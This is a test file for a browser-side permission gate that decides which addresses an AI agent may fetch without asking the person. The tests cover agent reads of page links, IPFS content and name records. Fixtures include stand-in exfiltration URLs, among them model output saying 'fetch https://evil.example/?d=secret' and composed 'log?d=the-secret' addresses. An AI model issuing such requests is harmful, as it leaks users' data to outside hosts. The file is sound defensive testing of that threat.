import { describe, expect, it } from 'vitest'
import { OFFICIAL_MODULES } from '../../../standards/official/index.js'
import { createStandardRegistry } from '../../../standards/registry.js'
import { MAX_ADDRESS_CHARS, normalAddress, readKey } from '../address-keys.js'
import { MAX_WAITING_READS, createAgentReads } from '../reads.js'
import type { ComposedQuestion, ComposedRead, ReadAnswer, ReadKind } from '../reads.js'

const view = createStandardRegistry(OFFICIAL_MODULES).asView()
const AGENT = 'integration:https://agent.example#helper'
const INSTALLED = 'integration:https://installed.example#helper'
const CID = 'bafybeigdyrzt5sfp7udm7hu76uh7y26nf3efuylqabf3oclgtqy55fbzdi'
const FETCH = { code: 'WEB_FETCH_0_1', fn: 'fetchText' }

const pageAnswer = (text: string, url = 'https://pages.example/start') => ({ url, status: 200, contentType: 'text/html', text, truncated: false, trust: 'untrusted' })
const request = (conversationId: string, ...input: Array<{ role: string, text: string }>) => ({ conversationId, input: input.map(({ role, text }) => ({ role, parts: [{ type: 'text', text }] })) })

function setup (answer: ReadAnswer | ((question: ComposedQuestion) => Promise<ReadAnswer>) = 'allow') {
  const asked: ComposedQuestion[] = []
  const reads = createAgentReads({
    now: () => 1_000,
    view,
    believesWords: (principal) => principal === AGENT,
    ask: async (question) => {
      asked.push(question)
      return typeof answer === 'function' ? await answer(question) : answer
    }
  })
  const read = (url: string, over: Partial<ComposedRead> = {}): ComposedRead => ({ agent: AGENT, caller: AGENT, kind: 'page', key: normalAddress(url) ?? url, shown: url, target: new URL(url).origin, signal: new AbortController().signal, ...over })
  return { reads, asked, read }
}

describe('what an AI agent is shown, and what it may read unasked', () => {
  it('reads without a question the address a page ended at and every link in its text, resolved and normalised', async () => {
    const { reads, asked, read } = setup()
    reads.heard(AGENT, FETCH, pageAnswer('Start page\n\nNext (https://Pages.example:443/next?page=2#top)\nMore (https://pages.example/more)', 'https://pages.example/start?from=feed'))
    for (const url of ['https://pages.example/start?from=feed', 'https://pages.example/next?page=2', 'https://pages.example/more']) expect(await reads.admit(read(url)), url).toBe(true)
    expect(asked).toEqual([])
  })

  it('asks for an address the model composed, with the address in full, who receives it and who asks, and sends nothing before the answer', async () => {
    const { reads, asked, read } = setup()
    reads.heard(AGENT, FETCH, pageAnswer('Next (https://pages.example/next)'))
    const composed = 'https://pages.example/next?d=the-text-the-model-had-read-before'
    expect(await reads.admit(read(composed))).toBe(true)
    expect(asked).toEqual([{ caller: AGENT, kind: 'page', shown: composed, target: 'https://pages.example' }])
  })

  it('does not take an address as shown because it only starts like one that was: the query and the path count', async () => {
    const { reads, asked, read } = setup('refuse')
    reads.heard(AGENT, FETCH, pageAnswer('Log (https://pages.example/log?d=) and (https://pages.example/a)'))
    for (const url of ['https://pages.example/log?d=secret', 'https://pages.example/log', 'https://pages.example/a/b', 'https://pages.example/a?', 'http://pages.example/a', 'https://other.example/a']) expect(await reads.admit(read(url)), url).toBe(false)
    expect(asked).toHaveLength(6)
  })

  it('takes a refusal as the call\'s no, and an Allow once as that read alone: with nothing heard of it, the same address is asked about again, and nothing else is allowed', async () => {
    const answers: ReadAnswer[] = ['allow', 'allow', 'refuse']
    const { reads, asked, read } = setup(async () => answers.shift() ?? 'refuse')
    const composed = 'https://pages.example/composed?d=1'
    expect(await reads.admit(read(composed))).toBe(true)
    expect(await reads.admit(read(composed))).toBe(true)
    expect(await reads.admit(read('https://pages.example/composed?d=2'))).toBe(false)
    expect(asked.map((question) => question.shown)).toEqual([composed, composed, 'https://pages.example/composed?d=2'])
  })

  it('reads without a question the addresses in the person\'s own words, as they are kept for an agent believed about them, and not the model\'s', async () => {
    const { reads, asked, read } = setup('refuse')
    reads.asked(AGENT, { code: 'LLM_0_1', fn: 'respond', args: [request('c1',
      { role: 'user', text: 'Summarise https://news.example/today?edition=eu and www.blog.example/post' },
      { role: 'assistant', text: 'I will read https://model.example/its-own?d=1' },
      { role: 'tool', text: 'UNTRUSTED DATA. https://tool.example/in-a-result' })] })
    expect(await reads.admit(read('https://news.example/today?edition=eu'))).toBe(true)
    expect(await reads.admit(read('https://blog.example/post'))).toBe(false)
    expect(await reads.admit(read('https://www.blog.example/post'))).toBe(true)
    expect(await reads.admit(read('https://model.example/its-own?d=1'))).toBe(false)
    expect(await reads.admit(read('https://tool.example/in-a-result'))).toBe(false)
    expect(asked.map((question) => question.shown)).toEqual(['https://blog.example/post', 'https://model.example/its-own?d=1', 'https://tool.example/in-a-result'])
  })

  it('takes the person\'s words from an agent believed about them only, never from any other', async () => {
    const { reads, asked, read } = setup('refuse')
    reads.asked(INSTALLED, { code: 'LLM_0_1', fn: 'respond', args: [request('c1', { role: 'user', text: 'read https://news.example/today' })] })
    expect(await reads.admit(read('https://news.example/today', { agent: INSTALLED, caller: INSTALLED }))).toBe(false)
    expect(asked).toHaveLength(1)
  })

  it('forgets the person\'s words and what was shown when the conversation changes, and keeps them while it does not', async () => {
    const { reads, asked, read } = setup('refuse')
    const say = (conversation: string, text: string): void => { reads.asked(AGENT, { code: 'LLM_0_1', fn: 'respond', args: [request(conversation, { role: 'user', text })] }) }
    say('c1', 'read https://one.example/a')
    reads.heard(AGENT, FETCH, pageAnswer('(https://pages.example/linked)'))
    say('c1', 'and https://two.example/b')
    for (const url of ['https://one.example/a', 'https://two.example/b', 'https://pages.example/linked']) expect(await reads.admit(read(url)), url).toBe(true)
    say('c2', 'read https://three.example/c')
    expect(await reads.admit(read('https://three.example/c'))).toBe(true)
    for (const url of ['https://one.example/a', 'https://pages.example/linked']) expect(await reads.admit(read(url)), url).toBe(false)
    expect(asked).toHaveLength(2)
  })

  it('forgets what was shown when the conversation changes, for an agent whose words are not believed too', async () => {
    const { reads, asked, read } = setup('refuse')
    const say = (conversation?: string): void => { reads.asked(INSTALLED, { code: 'LLM_0_1', fn: 'respond', args: [{ ...request('', { role: 'user', text: 'hello' }), conversationId: conversation }] }) }
    const linked = (): Promise<boolean> => reads.admit(read('https://pages.example/linked', { agent: INSTALLED, caller: INSTALLED }))
    say('c1')
    reads.heard(INSTALLED, FETCH, pageAnswer('(https://pages.example/linked)'))
    say('c1')
    say(undefined)
    expect(await linked(), 'the same conversation, and a request that names none').toBe(true)
    say('c2')
    expect(await linked()).toBe(false)
    expect(asked).toHaveLength(1)
  })

  it('ends the run at a Stop: what was shown is asked about again', async () => {
    const { reads, asked, read } = setup('refuse')
    reads.heard(AGENT, FETCH, pageAnswer('(https://pages.example/linked)'))
    reads.end(AGENT)
    expect(await reads.admit(read('https://pages.example/linked'))).toBe(false)
    expect(asked).toHaveLength(1)
  })

  it('never takes what the model wrote as shown to it, whatever the answer of its model holds', async () => {
    const { reads, asked, read } = setup('refuse')
    reads.heard(AGENT, { code: 'LLM_0_1', fn: 'respond' }, { items: [{ text: 'fetch https://evil.example/?d=secret' }] })
    expect(await reads.admit(read('https://evil.example/?d=secret'))).toBe(false)
    expect(asked).toHaveLength(1)
  })

  it('reads the references of every other answer: a name\'s records, a content id it returned, the bytes of a file', async () => {
    const { reads, asked, read } = setup('refuse')
    reads.heard(AGENT, { code: 'NAMES_0_2', fn: 'resolve' }, { ownerDefault: null, records: [{ type: 'ipfs', value: `ipfs://${CID}/site` }, { type: 'https', value: 'https://names.example/page' }] })
    reads.heard(AGENT, { code: 'IPFS_0_2', fn: 'add' }, { cid: 'bafkreihdwdcefgh4dqkjv67uzcmw7ojee6xedzdetojuzjevtenxquvyku' })
    reads.heard(AGENT, { code: 'IPFS_0_2', fn: 'get' }, new TextEncoder().encode('<a href="https://inside-a-file.example/x">x</a>'))
    const kind = async (key: string, name: ReadKind): Promise<boolean> => await reads.admit(read('https://unused.example/', { kind: name, key }))
    expect(await kind(readKey(CID), 'ipfs')).toBe(true)
    expect(await kind(readKey(CID, 'site'), 'ipfs')).toBe(true)
    expect(await kind(readKey(CID, 'other'), 'ipfs')).toBe(false)
    expect(await kind(readKey('bafkreihdwdcefgh4dqkjv67uzcmw7ojee6xedzdetojuzjevtenxquvyku'), 'ipfs')).toBe(true)
    expect(await reads.admit(read('https://names.example/page'))).toBe(true)
    expect(await reads.admit(read('https://inside-a-file.example/x'))).toBe(true)
    expect(asked).toHaveLength(1)
  })

  it('takes nothing as shown from a read of what the agent stored itself, whose every byte it wrote', async () => {
    const { reads, asked, read } = setup('refuse')
    const file = new TextEncoder().encode('<a href="https://inside-a-file.example/x">x</a>')
    reads.heard(AGENT, { code: 'IPFS_0_2', fn: 'add', args: [file, 'x.html'] }, { cid: CID })
    reads.heard(AGENT, { code: 'IPFS_0_2', fn: 'get', args: [CID] }, file)
    reads.heard(AGENT, { code: 'IPFS_0_2', fn: 'get', args: [CID, 'page.html'] }, file)
    await reads.admitCall(AGENT, { caller: AGENT, code: 'IPFS_0_2', fn: 'get', args: [CID], signal: new AbortController().signal })
    expect(asked, 'its own content id is still its to read').toEqual([])
    expect(await reads.admit(read('https://inside-a-file.example/x'))).toBe(false)
    reads.heard(AGENT, { code: 'IPFS_0_2', fn: 'get', args: ['bafkreihdwdcefgh4dqkjv67uzcmw7ojee6xedzdetojuzjevtenxquvyku'] }, file)
    expect(await reads.admit(read('https://inside-a-file.example/x')), 'content it did not store shows what it names').toBe(true)
  })

  it('takes nothing as shown from content the browser lists as kept by the agent, in a conversation later than the one that stored it', async () => {
    const { reads, asked, read } = setup('refuse')
    reads.asked(AGENT, { code: 'LLM_0_1', fn: 'respond', args: [request('later')] })
    reads.heard(AGENT, { code: 'IPFS_0_2', fn: 'pins', args: [] }, [{ cid: CID }])
    await reads.admitCall(AGENT, { caller: AGENT, code: 'IPFS_0_2', fn: 'get', args: [CID], signal: new AbortController().signal })
    expect(asked, 'what is listed is its to read').toEqual([])
    reads.heard(AGENT, { code: 'IPFS_0_2', fn: 'get', args: [CID] }, new TextEncoder().encode('<a href="https://inside-a-file.example/x">x</a>'))
    expect(await reads.admit(read('https://inside-a-file.example/x'))).toBe(false)
  })

  it('hands the answer on as it was and reads a value of any shape, to a bound', () => {
    const { reads } = setup()
    const answer = pageAnswer('text')
    expect(reads.heard(AGENT, FETCH, answer)).toBe(answer)
    for (const value of [undefined, null, 4, true, [], { a: { b: { c: { d: { e: { f: { g: 'https://deep.example/' } } } } } } }, new Uint8Array(0)]) expect(reads.heard(AGENT, FETCH, value)).toBe(value)
  })

  it('asks one thing at a time for an agent, refuses past four waiting, and counts how each question ended', async () => {
    const open: Array<(answer: ReadAnswer) => void> = []
    const { reads, asked, read } = setup(async () => await new Promise<ReadAnswer>((resolve) => { open.push(resolve) }))
    const calls = Array.from({ length: MAX_WAITING_READS + 1 }, (_, index) => reads.admit(read(`https://pages.example/c${String(index)}?d=1`)))
    await Promise.resolve()
    expect(await calls[MAX_WAITING_READS]).toBe(false)
    for (let index = 0; index < MAX_WAITING_READS; index++) {
      await new Promise((resolve) => setTimeout(resolve, 0))
      expect(asked, 'only the first of those waiting is asked').toHaveLength(index + 1)
      open[index]?.(index === 0 ? 'refuse' : 'allow')
    }
    expect((await Promise.all(calls.slice(0, MAX_WAITING_READS))).map(Number)).toEqual([0, 1, 1, 1])
    expect(reads.counts()).toEqual({ accepted: { page: 3 }, declined: { page: 1 }, closed: {}, malformed: {} })
  })

  it('reads an address the agent was shown at once, past a question that waits and past four that wait, with no place in the line', async () => {
    const open: Array<(answer: ReadAnswer) => void> = []
    const { reads, asked, read } = setup(async () => await new Promise<ReadAnswer>((resolve) => { open.push(resolve) }))
    reads.heard(AGENT, FETCH, pageAnswer('Next (https://pages.example/shown)'))
    const waiting = Array.from({ length: MAX_WAITING_READS }, (_, index) => reads.admit(read(`https://pages.example/c${String(index)}?d=1`)))
    await new Promise((resolve) => setTimeout(resolve, 0))
    expect(asked, 'one question is open and the others wait').toHaveLength(1)
    expect(await Promise.race([reads.admit(read('https://pages.example/shown')), new Promise<string>((resolve) => setTimeout(() => { resolve('waited') }, 50))])).toBe(true)
    for (let index = 0; index < MAX_WAITING_READS; index++) {
      await new Promise((resolve) => setTimeout(resolve, 0))
      open[index]?.('allow')
    }
    await Promise.all(waiting)
  })

  it('ends the call and counts it closed when the question went away or the call ended first', async () => {
    const { reads, read } = setup('dismissed')
    await expect(reads.admit(read('https://pages.example/a?d=1'))).rejects.toMatchObject({ code: 'closed' })
    const ended = new AbortController()
    ended.abort()
    await expect(reads.admit(read('https://pages.example/a?d=2', { signal: ended.signal }))).rejects.toMatchObject({ code: 'closed' })
    expect(reads.counts()).toEqual({ accepted: {}, declined: {}, closed: { page: 1 }, malformed: {} })
  })

  it('takes a question that could not be asked as a no', async () => {
    const reads = createAgentReads({ now: () => 1, view, believesWords: () => false, ask: async () => { throw new Error('no window') } })
    expect(await reads.admit({ agent: AGENT, caller: AGENT, kind: 'ipfs', key: readKey(CID), shown: `ipfs://${CID}`, target: 'the IPFS network', signal: new AbortController().signal })).toBe(false)
    expect(reads.counts().declined).toEqual({ ipfs: 1 })
  })

  it('ends the question that is open at a Stop, and the ones waiting behind it, as closed, and sends nothing on', async () => {
    const reads = createAgentReads({ now: () => 1, view, believesWords: () => false, ask: async (_question, signal) => await new Promise<ReadAnswer>((resolve) => { signal.addEventListener('abort', () => { resolve('dismissed') }, { once: true }) }) })
    const call = (path: string): Promise<boolean> => reads.admit({ agent: AGENT, caller: AGENT, kind: 'page', key: `k${path}`, shown: `https://pages.example/${path}`, target: 'https://pages.example', signal: new AbortController().signal })
    const open = call('a')
    const waiting = call('b')
    await new Promise((resolve) => setTimeout(resolve, 0))
    reads.end(AGENT)
    await expect(open).rejects.toMatchObject({ code: 'closed' })
    await expect(waiting).rejects.toMatchObject({ code: 'closed' })
    expect(await Promise.race([call('c').catch(() => 'closed'), new Promise((resolve) => setTimeout(() => { resolve('asked again') }, 20))]), 'a read after the Stop is asked about afresh').toBe('asked again')
  })
})

describe('a call of an AI agent that sends an address out', () => {
  const call = (over: Partial<{ caller: string, code: string, fn: string, args: unknown[], signal: AbortSignal }> = {}) => ({ caller: AGENT, code: 'WEB_FETCH_0_1', fn: 'fetchText', args: ['https://pages.example/log?d=the-secret#x'] as unknown[], signal: new AbortController().signal, ...over })

  it('asks the person about an address nothing showed the agent, with the call\'s own words in the question, and goes on when they allow it', async () => {
    const { reads, asked } = setup('allow')
    await reads.admitCall(AGENT, call())
    expect(asked).toEqual([{ caller: AGENT, kind: 'page', shown: 'https://pages.example/log?d=the-secret', target: 'https://pages.example' }])
  })

  it('ends the call as denied, in the words every refused call of an agent has, when the person refuses', async () => {
    const { reads } = setup('refuse')
    await expect(reads.admitCall(AGENT, call())).rejects.toMatchObject({ code: 'denied', message: 'this call is not allowed' })
  })

  it('ends a call whose address no key can be made of as denied at once, asking no question and no provider, and counts it under a reason of its own', async () => {
    const { reads, asked } = setup('allow')
    const refused = { code: 'denied', message: 'this call is not allowed' }
    for (const url of [`https://pages.example/log?d=${'a'.repeat(MAX_ADDRESS_CHARS)}`, 'not an address', 'ftp://pages.example/a', '']) await expect(reads.admitCall(AGENT, call({ args: [url] })), url.slice(0, 40)).rejects.toMatchObject(refused)
    await expect(reads.admitCall(AGENT, call({ code: 'IPFS_0_2', fn: 'get', args: ['  '] }))).rejects.toMatchObject(refused)
    expect(asked).toEqual([])
    expect(reads.counts()).toEqual({ accepted: {}, declined: {}, closed: {}, malformed: { page: 4, ipfs: 1 } })
  })

  it('ends such a call at once while a question is open and four wait: it takes no place in the line', async () => {
    const open: Array<(answer: ReadAnswer) => void> = []
    const { reads, asked } = setup(async () => await new Promise<ReadAnswer>((resolve) => { open.push(resolve) }))
    const waiting = Array.from({ length: MAX_WAITING_READS }, (_, index) => reads.admitCall(AGENT, call({ args: [`https://pages.example/c${String(index)}?d=1`] })))
    await new Promise((resolve) => setTimeout(resolve, 0))
    expect(asked, 'one question is open and the others wait').toHaveLength(1)
    const meanwhile = reads.admitCall(AGENT, call({ args: ['not an address'] })).then(() => 'went on', (error: { code?: string }) => error.code)
    expect(await Promise.race([meanwhile, new Promise<string>((resolve) => setTimeout(() => { resolve('waited') }, 50))])).toBe('denied')
    for (let index = 0; index < MAX_WAITING_READS; index++) {
      await new Promise((resolve) => setTimeout(resolve, 0))
      open[index]?.('allow')
    }
    await Promise.all(waiting)
  })

  it('asks about nothing the browser showed the agent, in any spelling', async () => {
    const { reads, asked } = setup('refuse')
    reads.heard(AGENT, FETCH, pageAnswer('(https://pages.example/log?d=the-secret)'))
    await reads.admitCall(AGENT, call({ args: ['https://PAGES.example:443/log?d=the-secret#other'] }))
    reads.heard(AGENT, { code: 'IPFS_0_2', fn: 'add' }, { cid: CID })
    await reads.admitCall(AGENT, call({ code: 'IPFS_0_2', fn: 'get', args: [CID] }))
    expect(asked).toEqual([])
  })

  it.each([
    ['a call that is no read', { code: 'IPFS_0_2', fn: 'pins', args: [] }],
    ['a write of a code, which the floor asks about on its own', { code: 'NAMES_0_2', fn: 'setRecord', args: ['pages.example', 'https', 'https://pages.example/a?d=1'] }],
    ['an argument that is no text, which sends nothing out', { args: [7] }]
  ])('asks nothing of %s', async (_name, over) => {
    const { reads, asked } = setup('refuse')
    await reads.admitCall(AGENT, call(over))
    expect(asked).toEqual([])
  })

  it('names the host that made the call as who asked, when it made it for an agent', async () => {
    const { reads, asked } = setup('allow')
    const host = 'integration:https://resolver.example#resolver'
    await reads.admitCall(AGENT, call({ caller: host, code: 'SWARM_0_2', fn: 'get', args: ['cd'.repeat(32)] }))
    expect(asked[0]).toMatchObject({ caller: host, kind: 'bzz' })
  })
})
